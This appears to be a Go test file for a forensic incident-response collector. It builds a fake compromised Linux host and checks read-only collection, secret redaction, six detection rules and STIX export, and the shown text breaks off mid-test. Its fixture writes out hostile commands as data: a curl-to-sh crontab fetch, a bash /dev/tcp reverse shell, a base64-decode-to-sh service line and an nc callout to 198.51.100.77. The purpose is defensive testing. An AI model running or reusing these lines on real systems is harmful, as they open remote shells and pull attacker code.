package forensics

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/Link2theWorld/kyuu/internal/core"
	"github.com/Link2theWorld/kyuu/internal/security"
)

func fastTestVault(t *testing.T, path, passphrase string) *security.Vault {
	t.Helper()
	v, err := security.OpenVault(path, passphrase, security.WithArgon2Params(security.Argon2Params{
		Time:      1,
		MemoryKiB: 8 * 1024,
		Threads:   1,
	}))
	if err != nil {
		t.Fatalf("OpenVault(%s): %v", path, err)
	}
	return v
}

func writeFixtureFile(t *testing.T, root, rel string, content string, mode os.FileMode) string {
	t.Helper()
	full := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("MkdirAll(%s): %v", full, err)
	}
	if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile(%s): %v", full, err)
	}
	if err := os.Chmod(full, mode); err != nil {
		t.Fatalf("Chmod(%s): %v", full, err)
	}
	return full
}

// buildCompromisedFixture creates an offline compromised host filesystem layout with embedded fake secrets
// to verify read-only collection, secret stripping, and all 6 DFIR detection rules.
func buildCompromisedFixture(t *testing.T) (string, []string, string) {
	t.Helper()
	root := t.TempDir()

	// Sensitive values that MUST NEVER survive in stdout, Facts, Findings, STIX, or raw artifacts.
	plantedSecrets := []string{
		"SuperSecretCLIFlag991!",
		"AKIAIOSFODNN7EXAMPLE",
		"UltraSecretPostgresPwd88",
		"sk-ant-api03-SuperSecretAnthropicKey1234567890",
		"ghp_1234567890abcdefghijklmnopqrstuvwxyz",
		"MIIEpAIBAAKCAQEAfakePrivateKeyBodyLine12345", "fakeLastLine",
	}

	writeFixtureFile(t, root, "meta/started_at", "2026-12-09T11:55:00Z\n", 0o644)
	writeFixtureFile(t, root, "meta/completed_at", "2026-12-09T11:55:04Z\n", 0o644)
	writeFixtureFile(t, root, "meta/uname.txt", "Linux prod-web-01 6.8.0-45-generic #45-Ubuntu SMP x86_64 GNU/Linux\n", 0o644)
	writeFixtureFile(t, root, "etc/hostname", "prod-web-01\n", 0o644)
	writeFixtureFile(t, root, "etc/os-release", "ID=ubuntu\nVERSION_ID=\"24.04\"\n", 0o644)
	writeFixtureFile(t, root, "proc/sys/kernel/random/boot_id", "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d\n", 0o644)
	writeFixtureFile(t, root, "etc/passwd", strings.Join([]string{
		"root:x:0:0:root:/root:/bin/bash",
		"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
		"deploy:x:1000:1000:deploy:/home/deploy:/bin/bash",
	}, "\n")+"\n", 0o644)
	writeFixtureFile(t, root, "etc/shadow", "root:!:19700:0:99999:7:::\n", 0o600)
	writeFixtureFile(t, root, "etc/sudoers", "deploy ALL=(ALL) NOPASSWD: /usr/bin/systemctl\n", 0o440)
	writeFixtureFile(t, root, "home/deploy/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBenignTestKey deploy@workstation\n", 0o600)

	// Real dropped payload binary under /dev/shm/xmrig so the script hashes it via sha256.
	minerPayload := "ELF-FAKE-MINER-PAYLOAD-BYTES-FOR-HASHING"
	minerSum := sha256.Sum256([]byte(minerPayload))
	expectedMinerSHA := hex.EncodeToString(minerSum[:])
	minerPath := writeFixtureFile(t, root, "dev/shm/xmrig", minerPayload, 0o755)

	// Process 1: systemd (PID 1)
	writeFixtureFile(t, root, "proc/1/status", "Name:\tsystemd\nPPid:\t0\nUid:\t0\t0\t0\t0\n", 0o644)
	writeFixtureFile(t, root, "proc/1/comm", "systemd\n", 0o644)
	writeFixtureFile(t, root, "proc/1/cmdline", "/sbin/init\x00", 0o644)
	writeFixtureFile(t, root, "proc/1/exe_target", "/usr/lib/systemd/systemd\n", 0o644)

	// Process 2: sshd (PID 812)
	writeFixtureFile(t, root, "proc/812/status", "Name:\tsshd\nPPid:\t1\nUid:\t0\t0\t0\t0\n", 0o644)
	writeFixtureFile(t, root, "proc/812/comm", "sshd\n", 0o644)
	writeFixtureFile(t, root, "proc/812/cmdline", "/usr/sbin/sshd\x00-D\x00", 0o644)
	writeFixtureFile(t, root, "proc/812/exe_target", "/usr/sbin/sshd\n", 0o644)

	// Process 3: chronyd (PID 905 - benign outbound NTP)
	writeFixtureFile(t, root, "proc/905/status", "Name:\tchronyd\nPPid:\t1\nUid:\t0\t0\t0\t0\n", 0o644)
	writeFixtureFile(t, root, "proc/905/comm", "chronyd\n", 0o644)
	writeFixtureFile(t, root, "proc/905/cmdline", "/usr/sbin/chronyd\x00", 0o644)
	writeFixtureFile(t, root, "proc/905/exe_target", "/usr/sbin/chronyd\n", 0o644)

	// Process 4: nginx worker (PID 1020, UID 33)
	writeFixtureFile(t, root, "proc/1020/status", "Name:\tnginx\nPPid:\t1\nUid:\t33\t33\t33\t33\n", 0o644)
	writeFixtureFile(t, root, "proc/1020/comm", "nginx\n", 0o644)
	writeFixtureFile(t, root, "proc/1020/cmdline", "nginx: worker process\x00", 0o644)
	writeFixtureFile(t, root, "proc/1020/exe_target", "/usr/sbin/nginx\n", 0o644)

	// Process 5: sh spawned by nginx (PID 4110, PPID 1020) -> suspicious_shell_lineage
	writeFixtureFile(t, root, "proc/4110/status", "Name:\tsh\nPPid:\t1020\nUid:\t33\t33\t33\t33\n", 0o644)
	writeFixtureFile(t, root, "proc/4110/comm", "sh\n", 0o644)
	writeFixtureFile(t, root, "proc/4110/cmdline", "/bin/sh\x00-c\x00/tmp/.dropper --password SuperSecretCLIFlag991! postgres://admin:UltraSecretPostgresPwd88@10.0.0.9:5432/prod\x00", 0o644)
	writeFixtureFile(t, root, "proc/4110/exe_target", "/usr/bin/dash\n", 0o644)

	// Process 6: unlinked `(deleted)` binary with secret env/arg spawned by sh (PID 4112, PPID 4110) + outbound C2
	writeFixtureFile(t, root, "proc/4112/status", "Name:\tnc\nPPid:\t4110\nUid:\t33\t33\t33\t33\n", 0o644)
	writeFixtureFile(t, root, "proc/4112/comm", "nc\n", 0o644)
	writeFixtureFile(t, root, "proc/4112/cmdline", "/tmp/.dropper\x00198.51.100.77\x004444\x00AWS_KEY=AKIAIOSFODNN7EXAMPLE\x00", 0o644)
	if err := os.Symlink("/tmp/.dropper (deleted)", filepath.Join(root, "proc/4112/exe")); err != nil {
		t.Fatalf("Symlink deleted exe: %v", err)
	}

	// Process 7: anonymous memfd reflective binary (PID 5001)
	writeFixtureFile(t, root, "proc/5001/status", "Name:\tkworker_u\nPPid:\t1\nUid:\t0\t0\t0\t0\n", 0o644)
	writeFixtureFile(t, root, "proc/5001/comm", "kworker_u\n", 0o644)
	writeFixtureFile(t, root, "proc/5001/cmdline", "[kworker/u8:0]\x00", 0o644)
	if err := os.Symlink("/memfd:implant (deleted)", filepath.Join(root, "proc/5001/exe")); err != nil {
		t.Fatalf("Symlink memfd exe: %v", err)
	}

	// Process 8: executable in /dev/shm with real readable file so SHA-256 is computed (PID 5002)
	writeFixtureFile(t, root, "proc/5002/status", "Name:\txmrig\nPPid:\t1\nUid:\t33\t33\t33\t33\n", 0o644)
	writeFixtureFile(t, root, "proc/5002/comm", "xmrig\n", 0o644)
	writeFixtureFile(t, root, "proc/5002/cmdline", "/dev/shm/xmrig\x00--donate-level=1\x00", 0o644)
	if err := os.Symlink(minerPath, filepath.Join(root, "proc/5002/exe")); err != nil {
		t.Fatalf("Symlink miner exe: %v", err)
	}

	// Network sockets: listening 22 & 80, benign inbound SSH on local :22, benign chronyd, and outbound C2 198.51.100.77:4444
	writeFixtureFile(t, root, "network/ss_tupna.txt", strings.Join([]string{
		`Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port  Process`,
		`tcp   LISTEN 0      128    0.0.0.0:22          0.0.0.0:*          users:(("sshd",pid=812,fd=3))`,
		`tcp   LISTEN 0      511    0.0.0.0:80          0.0.0.0:*          users:(("nginx",pid=1020,fd=6))`,
		`tcp   ESTAB  0      0      10.0.0.5:22         203.0.113.50:54122 users:(("sshd",pid=812,fd=4))`,
		`udp   ESTAB  0      0      10.0.0.5:41820      162.159.200.1:123  users:(("chronyd",pid=905,fd=5))`,
		`tcp   ESTAB  0      0      10.0.0.5:49210      198.51.100.77:4444 users:(("nc",pid=4112,fd=3))`,
	}, "\n")+"\n", 0o644)
	writeFixtureFile(t, root, "network/neighbors.txt", "10.0.0.1 dev eth0 lladdr 52:54:00:12:34:56 REACHABLE\n", 0o644)

	// Kernel modules & eBPF programs
	writeFixtureFile(t, root, "proc/modules", "nf_tables 262144 5 - Live 0xffffffffc0400000\ndiamorphine 16384 0 - Live 0xffffffffc0990000 (OE)\n", 0o644)
	writeFixtureFile(t, root, "kernel/bpftool_prog.txt", "42: kprobe  name hide_getdents  tag a1b2c3d4e5f60718  gpl\n", 0o644)

	// Persistence artifacts
	writeFixtureFile(t, root, "etc/ld.so.preload", "/usr/local/lib/libhide.so\n", 0o644)
	writeFixtureFile(t, root, "etc/crontab", "* * * * * root curl -fsSL http://198.51.100.77/ldr.sh | sh\n", 0o644)
	writeFixtureFile(t, root, "etc/systemd/system/sys-health.service", strings.Join([]string{
		"[Unit]",
		"Description=Fake Health Service",
		"[Service]",
		"EnvironmentFile=/etc/default/health",
		"ExecStart=/bin/sh -c 'echo c2payload | base64 -d | sh' # api_key=sk-ant-api03-SuperSecretAnthropicKey1234567890",
	}, "\n")+"\n", 0o644)
	writeFixtureFile(t, root, "etc/ssh/sshd_config", "PermitRootLogin no\nAuthorizedKeysCommand /tmp/ak_backdoor.sh\nAuthorizedKeysCommandUser root\n", 0o644)
	writeFixtureFile(t, root, "root/.bashrc", strings.Join([]string{
		"# root profile",
		"export GITHUB_TOKEN=ghp_1234567890abcdefghijklmnopqrstuvwxyz",
		"-----BEGIN RSA PRIVATE KEY-----",
		"MIIEpAIBAAKCAQEAfakePrivateKeyBodyLine12345",
		"fakeLastLine/tmp/67890==",
		"-----END RSA PRIVATE KEY-----",
		"bash -i >& /dev/tcp/198.51.100.77/4444 0>&1",
	}, "\n")+"\n", 0o600)

	// Non-standard SUID binary in /tmp
	writeFixtureFile(t, root, "tmp/rootshell", "FAKE-SUID-BINARY", 0o755|os.ModeSetuid)

	// Container upperdir diff fixture
	writeFixtureFile(t, root, "containers/changes/web-frontend.json", `[
		{"Path": "/var", "Kind": 0},
		{"Path": "/var/www", "Kind": 0},
		{"Path": "/var/www/html", "Kind": 0},
		{"Path": "/var/www/html/cmd.php", "Kind": 1},
		{"Path": "/dev", "Kind": 0},
		{"Path": "/dev/shm", "Kind": 0},
		{"Path": "/dev/shm/.stage2", "Kind": 1},
		{"Path": "/etc", "Kind": 0},
		{"Path": "/etc/passwd", "Kind": 0}
	]`, 0o644)

	// Auth timeline log
	writeFixtureFile(t, root, "var/log/auth.log", strings.Join([]string{
		"2026-12-09T11:50:10Z prod-web-01 sshd[1901]: Failed password for invalid user admin from 198.51.100.77 port 51002 ssh2",
		"2026-12-09T11:51:00Z prod-web-01 sshd[1910]: Accepted publickey for deploy from 198.51.100.77 port 51099 ssh2",
		"2026-12-09T11:52:15Z prod-web-01 sudo[1955]: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh -c /tmp/.dropper --token=ghp_1234567890abcdefghijklmnopqrstuvwxyz",
		"2026-12-09T11:53:00Z prod-web-01 useradd[1980]: new user: name=sysbackup, UID=0, GID=0, home=/root, shell=/bin/bash",
	}, "\n")+"\n", 0o640)

	return root, plantedSecrets, expectedMinerSHA
}

func snapshotDirTreeDigests(t *testing.T, root string) map[string]string {
	t.Helper()
	state := make(map[string]string)
	err := filepath.WalkDir(root, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, err := filepath.Rel(root, p)
		if err != nil {
			return err
		}
		info, err := os.Lstat(p)
		if err != nil {
			return err
		}
		if info.Mode()&os.ModeSymlink != 0 {
			linkDest, _ := os.Readlink(p)
			state[rel] = "symlink:" + linkDest
			return nil
		}
		if d.IsDir() {
			state[rel] = "dir"
			return nil
		}
		data, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		sum := sha256.Sum256(data)
		state[rel] = hex.EncodeToString(sum[:])
		return nil
	})
	if err != nil {
		t.Fatalf("WalkDir(%s): %v", root, err)
	}
	return state
}

func TestEmbeddedScriptMatchesScriptsDirAndReadOnlyContract(t *testing.T) {
	scriptPath := filepath.Join("..", "..", "scripts", "kyuu-forensic-collect.sh")
	info, err := os.Stat(scriptPath)
	if err != nil {
		t.Fatalf("stat %s: %v", scriptPath, err)
	}
	if info.Mode().Perm()&0o111 == 0 {
		t.Fatalf("expected executable 0755 permissions on %s, got %v", scriptPath, info.Mode().Perm())
	}

	onDisk, err := os.ReadFile(scriptPath)
	if err != nil {
		t.Fatalf("read %s: %v", scriptPath, err)
	}
	embedded := CollectorScript()
	if string(onDisk) != embedded {
		t.Fatalf("scripts/kyuu-forensic-collect.sh and embedded collect_script.sh drifted")
	}

	cmd := exec.Command("/bin/sh", "-n", scriptPath)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("POSIX /bin/sh -n syntax check failed: %v\n%s", err, string(out))
	}

	// Verify zero mutating shell commands exist in script body.
	forbiddenTokens := []string{"mktemp", "rm -rf", "chmod ", "chown ", "tee ", "dd if="}
	for _, tok := range forbiddenTokens {
		if strings.Contains(embedded, tok) {
			t.Fatalf("read-only forensic script must not contain mutating command %q", tok)
		}
	}
}

// Whoever tries passwords chooses how long the log is, and the names in it.
func TestLoginStaysInAFloodOfFailures(t *testing.T) {
	root := t.TempDir()
	log := "Dec  1 03:00:00 web sshd[7]: Accepted password for ops from 203.0.113.9 port 40022 ssh2\n" +
		strings.Repeat("Dec  1 04:00:00 web sshd[8]: Invalid user Accepted from 198.51.100.7 port 40022\n", 5000)
	if err := os.MkdirAll(filepath.Join(root, "var", "log"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "var", "log", "auth.log"), []byte(log), 0o600); err != nil {
		t.Fatal(err)
	}
	snap, _, err := CollectFromFixture(t.Context(), "web", root)
	if err != nil {
		t.Fatal(err)
	}
	if raw := snap.RawSections["auth_timeline"]; !strings.Contains(raw, "Accepted password for ops") || strings.Count(raw, "Invalid user") != 500 {
		t.Errorf("%d failures, and the login is not in\n%.400s", strings.Count(raw, "Invalid user"), raw)
	}
}

func TestCollectFromFixture_ZeroMutationsAndZeroSecretLeaks(t *testing.T) {
	fixtureRoot, plantedSecrets, expectedMinerSHA := buildCompromisedFixture(t)
	beforeState := snapshotDirTreeDigests(t, fixtureRoot)

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	snap, facts, err := CollectFromFixture(ctx, "prod-web-01", fixtureRoot)
	if err != nil {
		t.Fatalf("CollectFromFixture: %v", err)
	}

	afterState := snapshotDirTreeDigests(t, fixtureRoot)
	if len(beforeState) != len(afterState) {
		t.Fatalf("target filesystem file count changed during read-only collection: before=%d after=%d", len(beforeState), len(afterState))
	}
	for k, beforeDigest := range beforeState {
		if afterState[k] != beforeDigest {
			t.Fatalf("target path %q mutated during read-only collection: before=%s after=%s", k, beforeDigest, afterState[k])
		}
	}

	// Assert every canonical section was captured.
	for _, sec := range CanonicalSectionNames {
		if _, ok := snap.RawSections[sec]; !ok {
			t.Errorf("expected section %q in Snapshot.RawSections", sec)
		}
	}

	// Assert zero planted secret values survive anywhere in RawSections, JSON-serialized Snapshot, or Facts.
	snapJSON, err := json.Marshal(snap)
	if err != nil {
		t.Fatalf("json.Marshal(snap): %v", err)
	}
	factsJSON, err := json.Marshal(facts)
	if err != nil {
		t.Fatalf("json.Marshal(facts): %v", err)
	}
	for _, secret := range plantedSecrets {
		if strings.Contains(string(snapJSON), secret) {
			t.Fatalf("plaintext secret %q leaked into Snapshot JSON", secret)
		}
		if strings.Contains(string(factsJSON), secret) {
			t.Fatalf("plaintext secret %q leaked into Facts JSON", secret)
		}
		for sec, raw := range snap.RawSections {
			if strings.Contains(raw, secret) {
				t.Fatalf("plaintext secret %q leaked into RawSections[%q]", secret, sec)
			}
		}
	}

	for _, f := range facts {
		if err := core.ValidateEvidence(f.Data); err != nil {
			t.Fatalf("Fact %s (%s) failed core.ValidateEvidence: %v", f.Kind, f.Key, err)
		}
	}

	// Check parsed metadata, processes, sockets, kernel/ebpf, persistence, container diffs, auth events, and MACB timestamps.
	if snap.Meta.Hostname != "prod-web-01" || snap.Meta.BootID != "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d" {
		t.Fatalf("unexpected meta: %+v", snap.Meta)
	}

	procByPID := make(map[int]ProcessRecord)
	for _, p := range snap.Processes {
		procByPID[p.PID] = p
	}
	if !procByPID[4112].Deleted {
		t.Fatalf("expected PID 4112 to be flagged Deleted, got %+v", procByPID[4112])
	}
	if !procByPID[5001].Memfd {
		t.Fatalf("expected PID 5001 to be flagged Memfd, got %+v", procByPID[5001])
	}
	if !procByPID[5002].SuspiciousPath || procByPID[5002].SHA256 != expectedMinerSHA {
		t.Fatalf("expected PID 5002 (/dev/shm/xmrig) sha256=%s, got %+v", expectedMinerSHA, procByPID[5002])
	}

	if len(snap.KernelModules) != 2 || len(snap.EBPFPrograms) != 1 || snap.EBPFPrograms[0].Name != "hide_getdents" {
		t.Fatalf("unexpected kernel/ebpf records: kmods=%+v ebpf=%+v", snap.KernelModules, snap.EBPFPrograms)
	}
	if len(snap.Neighbors) != 1 || snap.Neighbors[0].MAC != "52:54:00:12:34:56" {
		t.Fatalf("unexpected neighbors: %+v", snap.Neighbors)
	}
	if len(snap.AuthEvents) != 4 {
		t.Fatalf("expected 4 parsed auth events, got %d: %+v", len(snap.AuthEvents), snap.AuthEvents)
	}
	if len(snap.FileTimestamps) < 4 {
		t.Fatalf("expected MACB file timestamps for critical files, got %+v", snap.FileTimestamps)
	}
}

func TestAllSixDFIRRulesAndMITRETags(t *testing.T) {
	fixtureRoot, plantedSecrets, _ := buildCompromisedFixture(t)
	snap, _, err := CollectFromFixture(context.Background(), "prod-web-01", fixtureRoot)
	if err != nil {
		t.Fatalf("CollectFromFixture: %v", err)
	}

	res := AnalyzeSnapshot(snap)
	if len(res.Findings) == 0 {
		t.Fatalf("expected DFIR findings on compromised snapshot, got 0")
	}

	byRule := make(map[string][]core.Finding)
	for _, f := range res.Findings {
		if err := core.ValidateEvidence(f.Evidence); err != nil {
			t.Fatalf("Finding %s failed ValidateEvidence: %v", f.RuleID, err)
		}
		rawF, _ := json.Marshal(f)
		for _, secret := range plantedSecrets {
			if strings.Contains(string(rawF), secret) {
				t.Fatalf("Finding %s leaked secret %q", f.RuleID, secret)
			}
		}
		byRule[f.RuleID] = append(byRule[f.RuleID], f)
	}

	expectedRules := []struct {
		ruleID   string
		wantSev  core.RiskLevel
		wantTags []string
	}{
		{RuleDeletedOrMemfdBinaryID, core.RiskCritical, []string{"T1620", "T1055"}},
		{RuleSuspiciousShellLineageID, core.RiskCritical, []string{"T1059.004", "T1190"}},
		{RuleLDPreloadHookID, core.RiskCritical, []string{"T1574.006"}},
		{RuleSuspiciousPersistenceID, core.RiskCritical, []string{"T1053.003", "T1543.002"}},
		{RuleContainerLayerTamperID, core.RiskCritical, []string{"T1505.003"}},
		{RuleOutboundC2ProcessID, core.RiskCritical, []string{"T1071"}},
	}

	for _, exp := range expectedRules {
		fList := byRule[exp.ruleID]
		if len(fList) == 0 {
			t.Fatalf("expected rule %s to fire, but got 0 findings", exp.ruleID)
		}
		hasCritOrExpected := false
		tagHit := make(map[string]bool)
		for _, f := range fList {
			if f.Severity == exp.wantSev {
				hasCritOrExpected = true
			}
			for _, tag := range ExtractFindingMITRE(f) {
				tagHit[tag] = true
			}
		}
		if !hasCritOrExpected {
			t.Errorf("rule %s did not produce severity %s: %+v", exp.ruleID, exp.wantSev, fList)
		}
		for _, wantTag := range exp.wantTags {
			if !tagHit[wantTag] {
				t.Errorf("rule %s missing expected MITRE tag %s (got %v)", exp.ruleID, wantTag, tagHit)
			}
		}
	}

	// Ensure outbound_c2_process ONLY fired on PID 4112 (198.51.100.77:4444) and NOT on inbound sshd:22 or benign chronyd:123.
	if len(byRule[RuleOutboundC2ProcessID]) != 1 {
		t.Fatalf("expected exactly 1 outbound_c2_process finding (excluding sshd inbound & chronyd), got %d: %+v",
			len(byRule[RuleOutboundC2ProcessID]), byRule[RuleOutboundC2ProcessID])
	}
	c2Ev := byRule[RuleOutboundC2ProcessID][0].Evidence
	if mapInt(c2Ev, "pid") != 4112 || mapStr(c2Ev, "remote_addr") != "198.51.100.77" {
		t.Fatalf("unexpected outbound C2 correlation evidence: %+v", c2Ev)
	}

	// Verify core.Registry plugin registration & evaluation parity.
	reg := core.NewRegistry()
	if err := RegisterAll(reg, nil, nil); err != nil {
		t.Fatalf("RegisterAll: %v", err)
	}
	if len(reg.Rules()) != 20 {
		t.Fatalf("expected 20 registered DFIR rules, got %d", len(reg.Rules()))
	}
}

func TestDockerContainerDiffWebshellAndReadOnlyProxy(t *testing.T) {
	rawChanges := []byte(`[
		{"Path": "/var", "Kind": 0},
		{"Path": "/var/www", "Kind": 0},
		{"Path": "/var/www/html", "Kind": 0},
		{"Path": "/var/www/html/shell.php", "Kind": 1},
		{"Path": "/usr/share/nginx/html/api.jsp", "Kind": 1},
		{"Path": "/inetpub/wwwroot/backdoor.aspx", "Kind": 1},
		{"Path": "/app/public/exec.py", "Kind": 1},
		{"Path": "/srv/www/app/hook.js", "Kind": 0},
		{"Path": "/tmp/kworker.sh", "Kind": 1},
		{"Path": "/dev/shm/loader.elf", "Kind": 1},
		{"Path": "/etc/passwd", "Kind": 0},
		{"Path": "/etc/ld.so.preload", "Kind": 1},
		{"Path": "/var/log/auth.log", "Kind": 2}
	]`)

	items, err := ParseDockerChangesJSON("c123456789ab", "prod-nginx", "nginx:1.27-alpine", rawChanges)
	if err != nil {
		t.Fatalf("ParseDockerChangesJSON: %v", err)
	}

	// Intermediate parent directories (/var, /var/www, /var/www/html) must be filtered out.
	if len(items) != 10 {
		t.Fatalf("expected 10 leaf container diff items (parent dirs suppressed), got %d: %+v", len(items), items)
	}

	webshellCount := 0
	categories := make(map[string]int)
	for _, it := range items {
		// Entrypoints change the accounts, and browsers run the .js files.
		if ordinary := it.Path == "/etc/passwd" || it.Path == "/srv/www/app/hook.js"; it.Suspicious == ordinary {
			t.Errorf("suspicious = %v: %+v", it.Suspicious, it)
		}
		categories[it.Category]++
		if it.Category == "webshell" {
			webshellCount++
		}
	}
	if webshellCount != 4 {
		t.Fatalf("expected 4 webshells (.php, .jsp, .aspx, .py), got %d (%v)", webshellCount, categories)
	}
	if categories["dropped_binary"] != 2 || categories["ld_preload"] != 1 || categories["log_tamper"] != 1 {
		t.Fatalf("unexpected category breakdown: %v", categories)
	}

	// Direct docker.sock must be forbidden.
	if err := new(Snapshot).AddContainerDiffs(context.Background(), nil, "unix:///var/run/docker.sock"); !errors.Is(err, ErrDirectDockerSocketForbidden) {
		t.Fatalf("expected ErrDirectDockerSocketForbidden, got %v", err)
	}

	// Mock read-only HTTP docker-socket-proxy.
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet {
			t.Errorf("expected strictly read-only GET request, got %s", r.Method)
			http.Error(w, "forbidden", http.StatusMethodNotAllowed)
			return
		}
		switch r.URL.Path {
		case "/containers/json":
			_, _ = w.Write([]byte(`[{"Id":"abc123456789","Names":["/api-web"],"Image":"php:8.3-fpm"}]`))
		case "/containers/abc123456789/changes":
			_, _ = w.Write([]byte(`[{"Path":"/var/www/html/pwn.php","Kind":1}]`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	fc := NewForensicCollector(nil, srv.Client())
	fixtureRoot, _, _ := buildCompromisedFixture(t)
	snap, _, err := fc.CollectSnapshot(context.Background(), core.TargetConfig{
		ID:             "prod-web-01",
		Type:           core.TargetTypeFixture,
		FixturePath:    fixtureRoot,
		DockerProxyURL: srv.URL,
	})
	if err != nil {
		t.Fatalf("CollectSnapshot with DockerProxyURL: %v", err)
	}
	foundProxyWebshell := false
	for _, d := range snap.ContainerDiffs {
		if d.ContainerName == "api-web" && d.Path == "/var/www/html/pwn.php" && d.Category == "webshell" {
			foundProxyWebshell = true
		}
	}
	if !foundProxyWebshell {
		t.Fatalf("expected webshell from read-only Docker proxy to be merged into Snapshot.ContainerDiffs")
	}
}

func TestIncidentTimelineCausalCorrelationAndSTIX21Export(t *testing.T) {
	fixtureRoot, _, _ := buildCompromisedFixture(t)
	snap, _, err := CollectFromFixture(context.Background(), "prod-web-01", fixtureRoot)
	if err != nil {
		t.Fatalf("CollectFromFixture: %v", err)
	}

	trapTime := time.Date(2026, 12, 9, 11, 51, 30, 0, time.UTC)
	trapEvents := []core.TrapTriggerEvent{
		{
			ID:             "trig-01",
			TrapID:         "trap-env-aws",
			TokenID:        "tok-991",
			Tier:           core.TrapTierInternal,
			Kind:           core.TrapEventIntrusion,
			Host:           "prod-web-01",
			SourceIP:       "198.51.100.77",
			UserAgent:      "curl/8.5.0",
			RoutePath:      "/.internal/decoy",
			RequestSummary: "GET /.internal/decoy",
			TriggeredAt:    trapTime,
		},
	}

	res := AnalyzeSnapshotWithTraps(snap, nil, trapEvents)
	if len(res.Timeline) < 10 {
		t.Fatalf("expected merged timeline with auth, trap, macb, process, persistence, container, and findings; got %d", len(res.Timeline))
	}

	// Verify UTC timestamps, ascending chronological order, and cross-event IP causal linking for 198.51.100.77.
	foundTrapEvent := false
	foundCorrelatedChain := false
	for i, ev := range res.Timeline {
		if ev.Timestamp.Location() != time.UTC {
			t.Fatalf("timeline event %d (%s) timestamp not in UTC: %v", i, ev.ID, ev.Timestamp.Location())
		}
		if i > 0 && res.Timeline[i-1].Timestamp.After(ev.Timestamp) {
			t.Fatalf("timeline out of chronological order at %d: %s > %s", i, res.Timeline[i-1].Timestamp, ev.Timestamp)
		}
		if ev.Source == "canary_trap" {
			foundTrapEvent = true
			if ev.Severity != core.RiskIntrusion {
				t.Errorf("expected canary trap event severity INTRUSION, got %s", ev.Severity)
			}
			if ev.ParentEventID == "" || len(ev.RelatedIDs) == 0 {
				t.Errorf("expected canary trap from 198.51.100.77 to correlate with prior SSH auth event: %+v", ev)
			} else {
				foundCorrelatedChain = true
			}
		}
	}
	if !foundTrapEvent || !foundCorrelatedChain {
		t.Fatalf("expected correlated canary trap event in timeline (foundTrap=%v foundCorrelated=%v)", foundTrapEvent, foundCorrelatedChain)
	}

	// Export STIX 2.1 JSON and validate structure & object types.
	stixRaw, err := ExportSTIX21("7c9e6679-7425-40de-944b-e07fc1f90ae7", res)
	if err != nil {
		t.Fatalf("ExportSTIX21: %v", err)
	}

	var parsed struct {
		Type    string           `json:"type"`
		ID      string           `json:"id"`
		Objects []map[string]any `json:"objects"`
	}
	if err := json.Unmarshal(stixRaw, &parsed); err != nil {
		t.Fatalf("unmarshal STIX 2.1 JSON: %v", err)
	}
	if parsed.Type != "bundle" || parsed.ID != "bundle--7c9e6679-7425-40de-944b-e07fc1f90ae7" {
		t.Fatalf("unexpected STIX bundle header: type=%q id=%q", parsed.Type, parsed.ID)
	}

	stixIDRe := regexp.MustCompile(`^[a-z0-9-]+--[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$`)
	typeCounts := make(map[string]int)
	for _, obj := range parsed.Objects {
		otype, _ := obj["type"].(string)
		oid, _ := obj["id"].(string)
		specVer, _ := obj["spec_version"].(string)
		if specVer != "2.1" {
			t.Fatalf("STIX object %s (%s) missing spec_version=2.1 (got %q)", oid, otype, specVer)
		}
		if !stixIDRe.MatchString(oid) {
			t.Fatalf("STIX object ID %q violates OASIS <type>--<uuid> format", oid)
		}
		typeCounts[otype]++
	}

	for _, requiredType := range []string{"indicator", "observed-data", "attack-pattern", "incident", "relationship"} {
		if typeCounts[requiredType] == 0 {
			t.Fatalf("STIX 2.1 bundle missing required object type %q (counts=%v)", requiredType, typeCounts)
		}
	}
}

func mutateTarGzArchive(t *testing.T, srcPath, dstPath string, mutator func(files map[string][]byte)) {
	t.Helper()
	raw, err := os.ReadFile(srcPath)
	if err != nil {
		t.Fatalf("ReadFile(%s): %v", srcPath, err)
	}
	files, err := unpackVerifiedTarGz(raw)
	if err != nil {
		t.Fatalf("unpackVerifiedTarGz: %v", err)
	}
	mutator(files)

	var buf bytes.Buffer
	gzw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gzw)

	for name, content := range files {
		hdr := &tar.Header{
			Typeflag: tar.TypeReg,
			Name:     name,
			Size:     int64(len(content)),
			Mode:     0o444,
			ModTime:  time.Now().UTC(),
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("WriteHeader(%s): %v", name, err)
		}
		if _, err := tw.Write(content); err != nil {
			t.Fatalf("Write(%s): %v", name, err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("tar.Close: %v", err)
	}
	if err := gzw.Close(); err != nil {
		t.Fatalf("gzip.Close: %v", err)
	}
	if err := os.WriteFile(dstPath, buf.Bytes(), 0o600); err != nil {
		t.Fatalf("WriteFile(%s): %v", dstPath, err)
	}
}

func TestSealAndVerifyEvidenceBundle_PlainEncryptedTamperAndLedger(t *testing.T) {
	fixtureRoot, plantedSecrets, _ := buildCompromisedFixture(t)
	snap, _, err := CollectFromFixture(context.Background(), "prod-web-01", fixtureRoot)
	if err != nil {
